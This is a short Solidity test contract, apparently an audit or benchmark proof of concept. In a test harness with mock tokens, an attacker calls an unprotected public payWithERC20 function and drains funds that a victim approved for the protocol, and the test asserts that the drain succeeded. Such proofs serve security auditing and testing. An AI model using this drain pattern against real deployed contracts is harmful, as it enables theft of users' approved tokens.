// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9014_L08b1_r2 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xCAFE);
        address attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        // Normal setup: victim holds tokens and approves the protocol so it can
        // charge fees during normal agent creation (documented use).
        _setupVictim(victim);

        uint256 before = mockToken.balanceOf(attacker);
        // payWithERC20 is public and has no access control: anyone can pull
        // from any address that approved the protocol.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);
        uint256 afterBal = mockToken.balanceOf(attacker);
        assertEq(afterBal - before, 1000e18, "attacker did not drain approved funds");
    }

    function _setupVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
